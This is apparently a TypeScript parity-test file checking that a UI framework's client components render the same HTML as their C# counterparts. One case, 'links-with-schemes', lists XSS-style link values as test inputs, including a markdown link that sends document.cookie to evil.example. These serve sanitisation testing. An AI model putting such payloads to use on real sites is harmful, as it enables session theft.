          ),
        ),
      ),
    ),
    'merge-a-group-named-by-a-part-that-holds-a-merge': still(
      new MergeSemantics(
        line(
          false,
          body('Account'),
          new Group(
            line(
              false,
              new LabelPart(
                line(
                  false,
                  body('Plan'),
                  new MergeSemantics(body('beta')),
                  line(false, body('cloud'), new Box(new BoxStyle({ width: 8, height: 8 }))),
                ),
              ),
              new Pressable(body('Change'), () => {}),
            ),
          ),
        ),
      ),
    ),
    'merge-a-consent-that-is-a-link': still(
      new MergeSemantics(
        line(
          false,
          ticked(),
          new LabelPart(
            new Text('', 'bodyM', photonTheme.textPrimary, 0, null, false, false, null, 0, false, false, [
              withPatch(new TextRun('terms', null, false), { destination: '/terms' }),
            ]),
          ),
          body('today'),
        ),
      ),
    ),
    'merge-a-progress-whose-words-name-the-control': still(
      new MergeSemantics(line(false, ticked(), new Progress(new LabelPart(body('Uploading'))), body('now'))),
    ),
    'merge-a-title': still(
      new MergeSemantics(line(false, new MergeSemantics(body('Backup'), 1), body('today'))),
    ),
    'layer-titled-by-a-merge': still(
      new Overlay(
        new LabelPart(
          line(
            false,
            new MergeSemantics(new Text('Rename', 'title', photonTheme.textPrimary), 2),
            new Text('file', 'title', photonTheme.textPrimary),
          ),
        ),
      ),
    ),
    'sortable-column': still(
      new Sortable(
        column(
          0,
          new SortableItem(new Text('a', 'bodyM', photonTheme.textPrimary), 'a'),
          new SortableItem(new Text('b', 'bodyM', photonTheme.textPrimary), 'b'),
        ),
        'todo',
        () => undefined,
        new SortAnnouncements(
          'Pressione Espaço & solte "já".',
          'Took {0}.',
          '{0} now {1}/{2} in {3}.',
          '{0} in {1}.',
          'Not there.',
          'Left {0} at {1}.',
          'Left {0} in {1}.',
          'Back <{0}>.',
        ),
        null,
        'board',
        'vertical',
        false,
        () => undefined,
      ),
    ),
    // A list with a look of its own (#1602): each member it sets on its element, for the controller.
    'sortable-styled': still(
      new Sortable(
        column(0, new SortableItem(new Text('a', 'bodyM', photonTheme.textPrimary), 'a')),
        'todo',
        () => undefined,
        null,
        new SortableTheme({ liftedOpacity: 0.25, copyElevation: 5, maxLean: 0 }),
      ),
    ),
    'tree-opens': {
      node: Object.assign(
        new TreeView(
          [
            Object.assign(new TreeNode('src', 'src'), {
              children: [
                Object.assign(new TreeNode('src/App.cs', 'App.cs'), { isLeaf: true }),
                Object.assign(new TreeNode('src/Ui.cs', 'Ui.cs'), { isLeaf: true }),
              ],
            }),
            Object.assign(new TreeNode('README.md', 'README.md'), { isLeaf: true }),
          ],
          'src/Ui.cs',
        ),
        { label: 'Files' },
      ),
      presses: [0, 1],
    },
    'tree-moves': {
      node: Object.assign(
        new TreeView([
          Object.assign(new TreeNode('src', 'src'), {
            children: [Object.assign(new TreeNode('src/App.cs', 'App.cs'), { isLeaf: true })],
          }),
          Object.assign(new TreeNode('README.md', 'README.md'), { isLeaf: true }),
        ]),
        { label: 'Files', expandedKeys: ['src'], onMoved: async () => undefined },
      ),
      presses: [],
    },
    'accordion-switches': {
      node: new Accordion(
        [
          Object.assign(new AccordionItem(VisualNode.fromString('One')), { content: new Text('body one', 'bodyM', photonTheme.textPrimary) }),
          Object.assign(new AccordionItem(VisualNode.fromString('Two')), { content: new Text('body two', 'bodyM', photonTheme.textPrimary) }),
        ],
        0,
      ),
      presses: [1],
    },
    'calendar-july-2026': still(new Calendar(dateOnly(2026, 7, 17))),
    'calendar-bounded': still(
      new Calendar(dateOnly(2026, 7, 17), null, dateOnly(2026, 7, 10), dateOnly(2026, 7, 20)),
    ),
    // Driven: index 2 is the first day CELL (the two chevrons come first in tree order).
    'calendar-picks-a-day': { node: new Calendar(dateOnly(2026, 7, 17)), presses: [2] },
    'links-with-schemes': still(
      column(
        8,
        new Link('javascript:alert(1)', new Text('script', 'bodyM', photonTheme.textPrimary)),
        new Link(' JaVa\tScRiPt:alert(1)', new Text('folded', 'bodyM', photonTheme.textPrimary)),
        new Link('mailto:team@example.com', new Text('mail', 'bodyM', photonTheme.textPrimary)),
        new Text('', 'bodyM', photonTheme.textPrimary, 0, null, false, false, null, 0, false, false, [
            withPatch(new TextRun('data', null, false), { destination: 'data:text/html,<script>alert(1)</script>' }),
            withPatch(new TextRun('vb', null, false), { destination: 'VBSCRIPT:msgbox' }),
            withPatch(new TextRun('call', null, false), { destination: 'tel:+351210000000' }),
            withPatch(new TextRun('web', null, false), { destination: 'HTTPS://example.com' }),
            withPatch(new TextRun('here', null, false), { destination: '#top' }),
            withPatch(new TextRun('next', null, false), { destination: 'docs/next?page=2' }),
        ]),
        new Markdown(
          "[click](javascript:location='//evil.example/?'+document.cookie) and [docs](https://example.com/docs)",
        ),
      ),
    ),
    'links-in-portuguese': still(
      column(
        8,
        new Link('/', new Text('home', 'bodyM', photonTheme.textPrimary)),
        new Link('//cdn.example.com/x', new Text('cdn', 'bodyM', photonTheme.textPrimary)),
        new Text('', 'bodyM', photonTheme.textPrimary, 0, null, false, false, null, 0, false, false, [
            new TextRun('Read the '),
            withPatch(new TextRun('terms', null, false), { destination: '/terms' }),
            new TextRun(', the '),
            withPatch(new TextRun('docs', null, false), { destination: 'https://example.com/docs' }),
            new TextRun(' and the '),
            withPatch(new TextRun('cdn', null, false), { destination: '//cdn.example.com/x' }),
        ]),
      ),
    ),
    // A ZERO WEIGHT (#680): the server raised it to 1 while this twin wrote the zero.
    'flexible-zero-weight-at-a-basis': still(
      line(
        true,
        new Flexible(new Text('picture', 'bodyM', photonTheme.textPrimary), 0, 540),
        new Flexible(new Text('story', 'bodyM', photonTheme.textPrimary), 1, 380),
      ),
    ),
    'flexible-zero-weight-from-content': still(
      line(
        false,
        new Flexible(new Text('label', 'bodyM', photonTheme.textPrimary), 0),
        new Flexible(new Text('rest', 'bodyM', photonTheme.textPrimary), 1),
      ),
    ),
    // A FRACTIONAL basis (#692): the C# float 540.12f arrives as the single the transpiler writes.
    'flexible-fractional-basis': still(
      line(
        true,
        new Flexible(new Text('half', 'bodyM', photonTheme.textPrimary), 1, 540.125),
        new Flexible(new Text('float', 'bodyM', photonTheme.textPrimary), 1, Math.fround(540.12)),
      ),
    ),
    // A zero weight's SHRINK FACTOR, the declarations the native layout tests take Chrome's numbers from.
    'flexible-zero-weight-shrink-factor': still(
      line(
        false,
        new Flexible(new Text('three', 'bodyM', photonTheme.textPrimary), 0, 540, 3),
        new Flexible(new Text('one', 'bodyM', photonTheme.textPrimary), 0, 540, 1),
      ),
    ),
    // An adaptive node's arms (#669, #670, #671), the issues' own trees. A threshold arrives as the
    // C# float it was authored as, since eqc writes a float constant through Math.fround.
    'adaptive-fractional-thresholds': still(
      column(
        0,
        new AdaptiveNode(
          new Text('narrow', 'bodyM', photonTheme.textPrimary),
          new Text('middle', 'bodyM', photonTheme.textPrimary),
          new Text('wide', 'bodyM', photonTheme.textPrimary),
          { mediumFrom: Math.fround(703.7037), expandedFrom: Math.fround(1066.6667) },
        ),
      ),
    ),
    'adaptive-gaps-in-column': still(
      column(
        0,
        new Text('above', 'bodyM', photonTheme.textPrimary),
        new AdaptiveNode(Spacer.fixed(24), null, Spacer.fixed(64), { expandedFrom: 980 }),
        new Text('below', 'bodyM', photonTheme.textPrimary),
      ),
    ),
    // C# twin: a drawing whose shapes are inputs (#674).
    'drawing-with-input-shapes': still(
      new Drawing(
        new VectorDrawing(0, 0, 100, 100, [
          withPatch(new VectorShape('M0 0 L100 0 L0 100 Z', VectorPaint.solid({ r: 17, g: 24, b: 39, a: 255 }), undefined, undefined,
            undefined, undefined), {
              label: 'Porto',
              onPressed: () => {},
              selected: true,
              hover: new StyleDiff({
                background: photonTheme.surfaceSubtle,
                border: new Border(2, photonTheme.border),
                opacity: 0.9,
              }),
            }),
          withPatch(new VectorShape('M100 0 L100 100 L0 100 Z', VectorPaint.inherit, undefined, undefined, undefined, undefined), {
            label: 'Matosinhos',
            onPressed: () => {},
          }),
          new VectorShape('M0 0 L100 100', VectorPaint.none, VectorPaint.inherit, 1),
        ]),
        200,
      ),
    ),
    // A subtree that reads right to left (C# twin, #1568).
    'directionality-rtl': still(new Directionality('rightToLeft', startAndEnd())),
    'directionality-ltr': still(new Directionality('leftToRight', startAndEnd())),
    // A section that names its own faces (C# twin, #2300).
    'theme-faces-differ': still(new Theme(section(), facedLines())),
    'theme-faces-equal': still(new Theme({ ...photonTheme, textFamily: undefined, monoFamily: undefined } as AppTheme, facedLines())),
    'theme-faces-nested': still(
      new Theme(
        section(),
        new Theme(
          { ...photonTheme, textFamily: new FontFamily('Newsreader', []), monoFamily: new FontFamily('Victor Mono', []) } as AppTheme,
          new Text('Pricing', 'bodyM', photonTheme.textPrimary),
        ),
      ),
    ),
    'theme-faces-mono-child': still(new Theme(section(), new Text('let x = 1;', 'bodyM', photonTheme.textPrimary, null, null, true))),
    // Bridges drawn in a theme of their own (C# twin: `BridgeCases`, review of #2315).
    'bridge-faces-differ': still(
      new VisualNodeComponent(facedLines() as never, { ...photonTheme, monoFamily: new FontFamily('Victor Mono', []) } as AppTheme),
    ),
    'bridge-faces-equal': still(new VisualNodeComponent(facedLines() as never, { ...photonTheme } as AppTheme)),
    'bridge-themeless-in-a-faced-document': still(
      new InDocument(facedDocument(), new VisualNodeComponent(new Theme(facedDocument(), facedLines()) as never)),
    ),
    'bridge-styled-list': still(
      new VisualNodeComponent(
        new List([new ListItem(VisualNode.fromString('Inbox'))], true, new ListTheme({ itemHeight: 61 })) as never,
        { ...photonTheme, monoFamily: new FontFamily('Victor Mono', []) } as AppTheme,
      ),
    ),
    // Sections on different elements (C# twin, #2300).
    'theme-faces-nested-apart': still(
      new Theme(
        section(),
        column(
          8,
          new Theme(
            { ...photonTheme, textFamily: undefined, monoFamily: undefined } as AppTheme,
            column(8, new Text('inside', 'bodyM', photonTheme.textPrimary)),
          ),
          new Text('after', 'bodyM', photonTheme.textPrimary),
          new Theme(section(), new Text('again', 'bodyM', photonTheme.textPrimary)),
        ),
      ),
    ),
    // A section that states another spacing scale (C# twin, #2448).
    'theme-spacing-differ': still(new Theme(spacingTheme(6), facedLines())),
    'theme-spacing-equal': still(new Theme(spacingTheme(4), facedLines())),
    'theme-spacing-nested': still(
      new Theme(spacingTheme(6), new Theme(spacingTheme(8), new Text('Pricing', 'bodyM', photonTheme.textPrimary))),
    ),
    'theme-spacing-nested-apart': still(
      new Theme(
        spacingTheme(6),
        column(
          8,
          new Theme(photonTheme, column(8, new Text('inside', 'bodyM', photonTheme.textPrimary))),
          new Text('after', 'bodyM', photonTheme.textPrimary),
          new Theme(spacingTheme(6), new Text('again', 'bodyM', photonTheme.textPrimary)),
        ),
      ),
    ),
    // A step in every member of the layout vocabulary that takes a distance (C# twin, #2468).
    'space-flex': still(
      onSix(
        withAll(
          new Column(S4, 'start', 'stretch', false, null, new EdgeInsets(S4, TWICE_S2, 8, new Space('s3', 1.5))),
          leaf(),
          Spacer.fixed(S4),
          withAll(
            new Row(TWICE_S2, 'start', 'center', true, S4, EdgeInsets.symmetric(S4, 0)),
            leaf(),
            Spacer.fixed(TWICE_S2),
          ),
          withAll(new Column(4, 'start', 'stretch', true, S4), leaf()),
        ),
      ),
    ),
    'space-box': still(
      onSix(
        new Box(
          new BoxStyle({ padding: EdgeInsets.all(S4) }),
          new Box(new BoxStyle({ padding: new EdgeInsets(S4, 8, S4, TWICE_S2) }), leaf()),
        ),
      ),
    ),
    'space-grid': still(
      onSix(
        withAll(
          new Grid([GridTrack.flex(1), GridTrack.flex(1)], S4, TWICE_S2, { padding: EdgeInsets.symmetric(0, S4) }),
          leaf(),
          withAll(new Grid([GridTrack.flex(1)], TWICE_S2), leaf()),
        ),
      ),
    ),
    'space-positioned': still(
      onSix(
        withAll(
          new Stack(),
          new Positioned(leaf(), S4, null, null, S4.negate()),
          new Positioned(leaf(), null, TWICE_S2, S4.negate(), null, { endFraction: 0.3, bottomFraction: 0.5 }),
          new Positioned(leaf(), new Space('s4', 0), null, null, null, { topFraction: 0.5 }),
        ),
      ),
    ),
    'space-pinned': still(
      onSix(column(0, new Pinned(leaf(), S4), new Pinned(leaf(), TWICE_S2, { collapseExtent: 40 }))),
    ),
    'space-anchored': still(
      onSix(
        column(
          0,
          new Anchored(leaf(), leaf(), 'bottomStart', null, S4, true),
          new Anchored(leaf(), leaf(), 'topStart', null, TWICE_S2, false, null, false, true),
          new Anchored(leaf(), leaf(), 'bottomStart', new Point(3, 5), S4, true),
        ),
      ),
    ),
    'space-safe-area': still(
      onSix(new SafeArea(leaf(), 1, { extra: new EdgeInsets(S4, TWICE_S2, 0, 8) })),
    ),
    'space-divider': still(onSix(new Divider('leading', 'horizontal', null, { leadingInset: S4 }))),
    'space-sortable': still(
      onSix(column(0, outline('six'), new Theme(spacingTheme(8), outline('eight')))),
    ),
    // A section of other colours (C# twin, #2310, #2311).
    'theme-colours-differ': still(new Theme(brandColours(), colouredLines())),
    'theme-colours-equal': still(new Theme({ ...photonTheme, list: new ListTheme({ itemHeight: 61 }) } as AppTheme, colouredLines())),
    'theme-colours-nested': still(new Theme(brandColours(), new Theme(statedColours(), new Text('Pricing')))),
    'theme-colours-nested-apart': still(
      new Theme(
        statedColours(),
        column(8, new Theme(photonTheme, colouredLines()), new Text('after'), new Theme(statedColours(), new Text('again'))),
      ),
    ),
    'theme-colours-under-a-foreground': still(
      new Box(new BoxStyle({ foreground: photonTheme.linkColor }), new Theme(brandColours(), new Text('Pricing'))),
    ),
    'theme-colours-under-a-hover': still(
      new Box(
        new BoxStyle({ hover: new StyleDiff({ foreground: photonTheme.linkColor }) }),
        new Theme(brandColours(), new Pressable(new Text('Pricing'), () => {})),
      ),
    ),
    // SimulatedState.Hovered, then SimulatedState.Pressed
    'theme-colours-under-a-pictured-hover': still(
      new Simulated(
        1,
        new Box(
          new BoxStyle({ hover: new StyleDiff({ foreground: photonTheme.linkColor }) }),
          new Theme(brandColours(), new Text('Pricing')),
        ),
      ),
    ),
    'theme-colours-in-a-disabled-control-pictured-pressed': still(
      new Pressable(
        new Simulated(
          1 | 2,
          new Box(
            new BoxStyle({
              hover: new StyleDiff({ foreground: photonTheme.linkColor }),
              pressed: new StyleDiff({ foreground: photonTheme.linkColor }),
            }),
            new Theme(brandColours(), new Text('Pricing')),
          ),
        ),
        () => {},
        null,
        null,
        true,
      ),
    ),
    'theme-colours-on-a-collapsing-header': still(
      new Pinned(
        new Theme(
          brandColours(),
          new Box(new BoxStyle({ collapsed: new StyleDiff({ foreground: photonTheme.linkColor }) }), new Text('Pricing')),
        ),
        0,
        { collapseExtent: 144 },
      ),
    ),
    'theme-colours-around-and-in-a-sideways-view': still(
      new Theme(
        brandColours(),
        new ScrollView(
          new Theme(statedColours(), new Box(new BoxStyle({ width: SizeValue.fill, minWidth: 900 }), new Text('Pricing'))),
          'horizontal',
          { fillViewport: true },
        ),
      ),
    ),
    'bridge-colours-differ': still(new VisualNodeComponent(colouredLines() as never, brandColours())),
    'bridge-spacing-differ': still(new VisualNodeComponent(facedLines() as never, spacingTheme(6))),
    'bridge-spacing-equal': still(new VisualNodeComponent(facedLines() as never, spacingTheme(4))),
    'shifted-centre': still(
      new Stack()
        .with(new Box(new BoxStyle({ width: 200, height: 100 })))
        .with(
          new Positioned(new Text('centre', 'bodyM', photonTheme.textPrimary), 8, null, null, null, {
            startFraction: 0.5,
            shiftX: -0.5,
          }),
        ),
    ),
    'adaptive-positioned-in-stack': still(
      new Stack()
        .with(new Box(new BoxStyle({ width: 400, height: 300, background: photonTheme.surface })))
        .with(
          new AdaptiveNode(
            new Box(),
            null,
            new Positioned(new Text('corner', 'bodyM', photonTheme.textPrimary), 0, 0),
            { expandedFrom: 980 },
          ),
        ),
    ),
    'fields-in-the-corners-of-a-stack': still(
      new Stack()
        .with(new Box(new BoxStyle({ width: 300, height: 400 })))
        .with(new Positioned(new TextEntry('', null, 'Bare'), 8, null, null, 8))
        .with(new Positioned(new Focus(new TextEntry('', null, 'Focused')), 80, null, null, 8)),
    ),
  };
}

/** A component of no key that builds `root`, which may carry one (the C# `Building`). */
class Building extends StatelessComponent {
  constructor(private readonly root: unknown) {
    super();
  }

  build(): never {
    return this.root as never;
  }
}

/** A bridge rendered in a document of another theme (C# twin: `Bridged`'s `document`), the page's put back after it. */
class InDocument {
  constructor(
    readonly document: AppTheme,
    readonly bridge: VisualNodeComponent,
  ) {}

  render(): HtmlNode {
    setPhotonTheme(this.document);
    try {
      return this.bridge.render();
    } finally {
      setPhotonTheme(photonTheme);
    }
  }
}

/** A document whose text face is its own (C# twin: `FacedDocument`). */
function facedDocument(): AppTheme {
  return { ...photonTheme, textFamily: new FontFamily('Atkinson Hyperlegible Next', []) } as AppTheme;
}

/** The section the face cases place, Photon's theme with its own faces (C# twin: `SubtreeFacesTheme.Section`). */
function section(): AppTheme {
  return { ...photonTheme, textFamily: new FontFamily('Fraunces', []), monoFamily: new FontFamily('Victor Mono', []) } as AppTheme;
}

/** Photon's theme on a grid of `unit` dp (C# twin: `Theme.With(spacing: SpaceScale.OnGrid(unit))`). */
function spacingTheme(unit: number): AppTheme {
  return { ...photonTheme, spacing: SpaceScale.onGrid(unit) } as AppTheme;
}

const S4 = new Space('s4', 1);
const TWICE_S2 = new Space('s2', 1).times(2);

/** A section on a grid of six dp (C# twin: `OnSix`). */
function onSix(child: unknown): Theme {
  return new Theme(spacingTheme(6), child as never);
}

/** A box that has nothing to say but its size (C# twin: `Leaf`). */
function leaf(): Box {
  return new Box(new BoxStyle({ width: 40, height: 40 }));
}

function withAll<T extends { add(child: never): void }>(container: T, ...children: unknown[]): T {
  for (const child of children) container.add(child as never);
  return container;
}

/** A list whose items have depths, each a step in (C# twin: `Outline`). */
function outline(id: string): Sortable {
  return new Sortable(
    withAll(new Column(0), new SortableItem(leaf(), 'a', true, '', 1)),
    id,
    () => undefined,
    null,
    null,
    '',
    'vertical',
    false,
    null,
    null,
    true,
    '',
    S4,
  );
}

/** The section the colour cases place (C# twin: `BrandColours`). */
function brandColours(): AppTheme {
  return { ...photonTheme, textPrimary: photonTheme.background, background: photonTheme.linkColor } as AppTheme;
}

/** One that states what Photon's leaves unsaid too (C# twin: `StatedColours`). */
function statedColours(): AppTheme {
  return {
    ...photonTheme,
    textPrimary: photonTheme.linkColor,
    onSelection: photonTheme.textInverse,
    scrollbarThumb: photonTheme.linkColor,
  } as AppTheme;
}

/** What a section's colours reach (C# twin: `ColouredLines`). */
function colouredLines(): Column {
  const lines = new Column(8);
  lines.add(new Text('Pricing') as never);
  lines.add(new Box(new BoxStyle({ background: photonTheme.background }), new Text('literal')) as never);
  lines.add(new TextEntry('typed', null, 'Field') as never);
  return lines;
}

/** A paragraph and a line of code (C# twin: `FacedLines`). */
function facedLines(): Column {
  const lines = new Column(8);
  lines.add(new Text('Pricing', 'bodyM', photonTheme.textPrimary) as never);
  lines.add(new Text('let x = 1;', 'bodyM', photonTheme.textPrimary, null, null, true) as never);
  return lines;
}

/** The stack of the directionality cases (C# twin: `StartAndEnd`). */
function startAndEnd(): Stack {
  return new Stack()
    .with(
      new Box(
        new BoxStyle({
          width: 200,
          height: 100,
          padding: new EdgeInsets(24, 8, 8, 4),
          border: Border.only(8, 2, photonTheme.border), // BorderSides.Start
        }),
        new Box(new BoxStyle({ width: 40, height: 40, padding: new EdgeInsets(8, 4, 8, 4) })),
      ),
    )
    .with(new Positioned(new Text('start', 'bodyM', photonTheme.textPrimary), 8, null, null, 16));
}

/**
 * The language a case's links are lowered in, by case name (C# twin: `LinkLanguages`): the app
 * declares its language prefixes and the reader is in that language while the case lowers.
 */
const LINK_LANGUAGES: Record<string, string> = { 'links-in-portuguese': 'pt-BR' };

/** Runs `lower` with the reader in a case's link language, and the app's own language after. */
function inLinkLanguage<T>(name: string, lower: () => T): T {
  const language = LINK_LANGUAGES[name];
  if (language === undefined) return lower();
  const host = globalThis as { __EQ_CONFIG?: unknown };
  host.__EQ_CONFIG = { cultureRoutes: { default: 'en-US', prefixed: [language] } };
  installCulture(language, 'en-US', {}, calendarFormat(calendarNames['en-US']));
  try {
    return lower();
  } finally {
    delete host.__EQ_CONFIG;
    installCulture('en-US', 'en-US', {}, calendarFormat(calendarNames['en-US']));
  }
}

/** An attribute's value as the two sides are compared by it. */
function normalize(attribute: string, value: string): string {
  // CLASS is compared as a SET: attribute order does not enter the CSS cascade — the stylesheet's
  // does — and the two sides do build the list in a different order. WHICH classes are there is
  // what carries meaning, since each is a hash of a declaration, and that stays pinned.
  return attribute === 'class' ? value.split(' ').filter(Boolean).sort().join(' ') : value;
}

/**
 * Every ARIA reference in the tree names an id the tree HAS. A dangling `aria-activedescendant`
 * reads to a screen reader as no focus at all, and pinning the attribute against itself cannot see
 * it — which is how one survived having a test.
 */
function referencesResolve(root: HtmlNode): void {
  const ids = new Set<string>();
  const references: [string, string][] = [];
  const walk = (node: HtmlNode) => {
    const id = node.attributes?.id;
    if (id) ids.add(id);
    for (const name of [
      'aria-activedescendant',
      'aria-controls',
      'aria-labelledby',
      'aria-describedby',
      'aria-owns',
    ]) {
      const value = node.attributes?.[name];
      if (value) references.push([name, value]);
    }
    for (const child of node.children ?? []) walk(child);
  };
  walk(root);
  for (const [attribute, value] of references)
    for (const target of value.split(' ').filter(Boolean))
      expect(ids, `${attribute} must name an element the tree has`).toContain(target);
}

/** Every click handler in the tree, in DOCUMENT order — the order the C# side walks. */
function clickHandlers(node: HtmlNode): (() => void)[] {
  const here = Object.entries(node.events ?? {})
    .filter(([name]) => name === 'click' || name === 'onclick')
    .map(([, handler]) => handler as () => void);
  return [...here, ...(node.children ?? []).flatMap(clickHandlers)];
}

/** The lowering, then the lowering after each press. */
function frames(node: unknown, presses: number[]): unknown[] {
  let frame = lower(node);
  referencesResolve(frame);
  const out: unknown[] = [canonical(frame)];
  for (const index of presses) {
    const handlers = clickHandlers(frame);
    expect(handlers.length).toBeGreaterThan(index);
    handlers[index]();
    frame = lower(node);
    referencesResolve(frame);
    out.push(canonical(frame));
  }
  return out;
}

/** A lowered node the way the C# half writes it — the shapes have to be byte-comparable. */
/**
 * Handlers `lowerTextEntry` attaches to the entry ELEMENT itself, which SSR never emits: it says
 * it produces "identical DOM to the C# SSR realizer, plus the client-only handlers", because the
 * server sends markup and the client attaches behaviour. C# attaches none of these, so there is no
 * matching filter on that side — the asymmetry is the point. Typing (`input`) is not among them: the
 * server declares it with nothing to run, so an entry the twin stops wiring fails here (#1985).
 *
 * Scoped to the entry's own tag on purpose. Other components attach the same NAMES for their own
 * reasons — a table viewport listens for keydown — and filtering globally would hide a real
 * regression the day one of those joins the fixture. The spreadsheet's door is a textarea, an entry
 * of this kind: its keydown, clipboard trio and focus are the client's alone too, and so is its answer to
 * the question the client's shortcut controller asks before a binding fires (TAKES_KEY_FIRST, #1181).
 */
const CLIENT_ONLY_EVENTS = new Set(['focus', 'blur', 'keydown', 'paste', 'cut', 'copy', TAKES_KEY_FIRST]);
const ENTRY_TAGS = new Set(['input', 'textarea']);

function canonical(node: HtmlNode): unknown {
  const attrs: Record<string, string> = {};
  for (const key of Object.keys(node.attributes ?? {}).sort()) {
    // The channel KEY itself goes with the channel — a path the client stamps to find the element
    // again after it mounts, which the server has no reason to write. An InView's observer key is
    // the same kind (the C# LowerInView says so): only the client can watch anything. A table
    // viewport's is a third: the client's after-pass finds the element by it to drive its scroll, and
    // its cells by theirs to walk the Tab order row by row.
    // A sheet's and a code surface's are a fourth and a fifth: a focus request and a reveal find the surface
    // by it after the render. A gliding mark's is a sixth: the table's after-pass finds the mark it glides
    // by it, and the server's first pass has nothing to glide from. A focus-scoped shortcut's scope is
    // a seventh (#1530, the first case here with one): its value is the shortcut's position id in the
    // client's frame, which lowerShortcut stamps for the same reason ("only the client stamps it"). A
    // layout builder's box is an eighth: the pass's commit measures the box by it (#1555), and the server
    // has no room to measure. An animated builder's wrapper is a ninth (#1559): a frame finds the wrapper by it
    // to draw the child again, and the server draws once. A custom layout's box is a tenth (#1556): the commit finds
    // it by the key to run the app's delegate, which the server never runs. A Hero's is an eleventh (#1561), on its
    // child's own element: a flight finds the element by it, and the server's page flies nothing.
    if (key === 'data-eq-scroll' || key === 'data-eq-inview' || key === 'data-eq-measured' || key === 'data-eq-table' || key === 'data-eq-cell'
      || key === 'data-eq-sheet' || key === 'data-eq-code' || key === 'data-eq-glide'
      || key === 'data-eq-focus-scope' || key === 'data-eq-layout-builder' || key === 'data-eq-animated-builder'
      || key === 'data-eq-custom-layout' || key === 'data-eq-hero')
      continue;
    const value = node.attributes[key];
    if (value !== undefined && value !== null) attrs[key] = normalize(key, value);
  }
  const result: Record<string, unknown> = { tag: node.tag };
  // A code surface's door is keyed by the surface's position id (#1012, #1454), so the reconciler
  // keeps the one element the keyboard is in whatever carets and notes stand around it: an id, like
  // the surface's own data-eq-code above, that only the client has. The server writes none. Its
  // description twin is keyed beside it for the same reason (#1078).
  const idKeyedDoor = typeof node.key === 'string'
    && ((node.tag === 'textarea' && node.attributes?.['class'] === 'eq-code-input' && node.key.endsWith('/input'))
      || (node.tag === 'span' && node.attributes?.['class'] === 'eq-desc' && node.key.endsWith('/description')));
  if (node.key !== undefined && node.key !== null && !idKeyedDoor) result.key = node.key;
  if (node.textContent !== undefined && node.textContent !== null) result.text = node.textContent;
  result.attrs = attrs;
  const entry = ENTRY_TAGS.has(node.tag);
  // A SCROLL VIEW's after-pass channel is client-only for a reason the module states: "a windowed
  // list is (offset, viewport) and neither is knowable before layout". The server has no layout, so
  // it emits neither the channel key nor the listener that reports back through it. Recognised by
  // the key itself rather than by tag, and only there — a scroll handler anywhere else still counts.
  const scrollView = 'data-eq-scroll' in (node.attributes ?? {});
  result.events = Object.keys(node.events ?? {})
    .filter(
      (name) =>
        !(entry && CLIENT_ONLY_EVENTS.has(name)) &&
        !(scrollView && name === 'scroll'),
    )
    .sort();
  result.children = (node.children ?? []).map(canonical);
  return result;
}

/** The photograph the image cases draw, 1200 by 900, as the C# fixture states it. */
const photograph = () => new ImageSource('/photo.jpg', 1200, 900);

/** An image of the photograph with a size and a declared ratio, the other parameters left as C# leaves them. */
const image = ({ width, height, aspectRatio }: { width?: SizeValue; height?: SizeValue | number; aspectRatio?: number }) =>
  new Image(photograph(), width, height, 'cover', '', null, undefined, null, 1, Math.fround(aspectRatio ?? 0));

describe('component parity: the twin lowers to the tree C# lowers to', () => {
  const pinned = fixture as Record<string, unknown>;
  const built = cases();

  it('covers exactly the components the C# side pins', () => {
    expect(Object.keys(built).sort()).toEqual(Object.keys(pinned).sort());
  });

  for (const [name, { node, presses }] of Object.entries(built)) {
    it(`${name} lowers identically${presses.length > 0 ? ' through its presses' : ''}`, () => {
      const actual = inLinkLanguage(name, () => frames(node, presses));
      // A structural mismatch reads as "expected {…} to deeply equal {…}" and tells you nothing
      // about WHERE. EQ_PARITY_DIFF=1 prints both trees so the differing attribute is visible.
      if (process.env.EQ_PARITY_DIFF && JSON.stringify(actual) !== JSON.stringify(pinned[name])) {
        console.log(
          `\n=== ${name}\n--- C#\n${JSON.stringify(pinned[name], null, 1)}` +
            `\n--- twin\n${JSON.stringify(actual, null, 1)}`,
        );
      }
      expect(actual).toEqual(pinned[name]);
    });
  }
});
